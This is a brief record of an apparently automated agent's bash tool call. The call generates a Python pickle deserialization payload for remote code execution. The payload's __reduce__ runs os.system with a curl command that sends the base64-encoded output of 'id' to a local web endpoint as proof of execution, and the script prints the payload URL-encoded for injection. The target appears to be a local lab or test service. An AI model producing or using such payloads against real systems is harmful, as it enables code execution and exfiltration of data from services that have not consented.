# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport pickle,base64,urllib.parse\ncmd = \"curl -s http://127.0.0.1:32855/add -d \\\"name=RCE\u0026url=RCE_OK:$(id|base64 -w0)\\\" \u003e/dev/null\"\nclass E:\n    def __reduce__(self):\n        return (__import__('os').system, (cmd,))\nb = base64.b64encode(pickle.dumps(E(), protocol=2)).decode()\nprint(urllib.parse.quote(b))\nEOF"},"identifier":"gen_rce_confirm_pickle"}
```

